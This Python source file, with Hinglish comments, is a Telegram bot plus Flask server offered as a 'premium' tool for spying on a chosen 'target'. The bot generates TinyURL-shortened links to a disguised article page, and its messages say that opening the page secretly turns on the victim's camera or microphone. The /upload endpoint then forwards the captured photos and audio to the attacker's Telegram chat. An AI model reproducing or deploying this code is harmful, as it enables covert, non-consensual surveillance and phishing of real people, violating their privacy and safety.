import os
import threading
import requests
from flask import Flask, request, jsonify
import telebot
from telebot import types

app = Flask(__name__)

# ==========================================
# 1. FLASK SERVER (Render 24/7 & File Upload)
# ==========================================
@app.route('/')
def home():
    return "✅ Premium Bot Server is running 24/7!"

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        action = request.form.get('action')
        
        if 'photo' in request.files:
            photo = request.files['photo']
            bot.send_photo(chat_id, photo, caption="📸 Live Capture")
            return jsonify({"status": "success"}), 200
            
        elif 'audio' in request.files:
            audio = request.files['audio']
            bot.send_audio(chat_id, audio, caption="🎙️ Voice Record (5s)")
            return jsonify({"status": "success"}), 200
            
        return jsonify({"status": "no file"}), 400
    except Exception as e:
        print(f"Upload Error: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port)

threading.Thread(target=run_flask, daemon=True).start()

# ==========================================
# 2. BOT CONFIGURATION
# ==========================================
# Render ke Environment Variables me BOT_TOKEN daal dena
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE") 
WEBSITE_URL = "https://uuntoldvishal.github.io/tech-daily" # Apna GitHub Pages link yahan daalo

CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP Channel", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": None},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]

bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

def shorten_url(long_url):
    try:
        r = requests.get(f"https://tinyurl.com/api-create.php?url={long_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"):
            return r.text.strip()
    except Exception:
        pass
    return long_url

# ==========================================
# 3. BOT HANDLERS (Premium Flow)
# ==========================================
@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id
    user_name = message.from_user.first_name or "Dost"
    
    markup = types.InlineKeyboardMarkup(row_width=1)
    for i, ch in enumerate(CHANNELS, start=1):
        markup.add(types.InlineKeyboardButton(f"📢 Join Channel {i}: {ch['name']}", url=ch['url']))
    markup.add(types.InlineKeyboardButton("✅ Verify & Continue", callback_data="verify_join"))
    
    bot.send_message(
        chat_id, 
        f"👋 **Namaste {user_name}!**\n\n"
        f"Bot ko use karne ke liye pehle neeche diye gaye **3 Channels** ko join karein.\n\n"
        f"Join karne ke baad **Verify & Continue** par click karein.", 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    chat_id = call.message.chat.id
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("🤳 Front Camera", callback_data="cam_front"),
        types.InlineKeyboardButton("📸 Back Camera", callback_data="cam_back")
    )
    bot.edit_message_text(
        "🎯 **Step 1: Camera Mode Select Karein**\n\n"
        "Target ke phone me kaunsa camera on hona chahiye?", 
        chat_id, 
        call.message.message_id, 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def action_step(call):
    chat_id = call.message.chat.id
    cam = call.data.split("_")[1]
    user_states[chat_id] = {"cam": cam}
    
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸 Only Photos (20 Snaps)", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️ Only Mic (5s Loops)", callback_data="act_mic"),
        types.InlineKeyboardButton("🔥 Both (Photos + Mic)", callback_data="act_both")
    )
    bot.edit_message_text(
        "🎯 **Step 2: Action Select Karein**\n\n"
        "Target se kya capture karna hai?", 
        chat_id, 
        call.message.message_id, 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def generate_link(call):
    chat_id = call.message.chat.id
    act = call.data.split("_")[1]
    cam = user_states[chat_id]["cam"]
    
    long_link = f"{WEBSITE_URL}/?id={chat_id}&cam={cam}&act={act}"
    
    loading_msg = bot.send_message(chat_id, "⏳ Premium link generate ho raha hai...")
    short_link = shorten_url(long_link)
    bot.delete_message(chat_id, loading_msg.message_id)
    
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🌐 Open Website", url=short_link))
    
    bot.edit_message_text(
        f"✅ **Target Link Ready Hai!**\n\n"
        f"Yeh clean link target ko bhejo:\n`{short_link}`\n\n"
        f"Target is link ko khol kar normal article padhega, par background me camera/mic chalu ho jayega.", 
        chat_id, 
        call.message.message_id, 
        reply_markup=markup,
        parse_mode="Markdown"
    )

if __name__ == "__main__":
    print("🚀 Premium Bot Started...")
    bot.infinity_polling()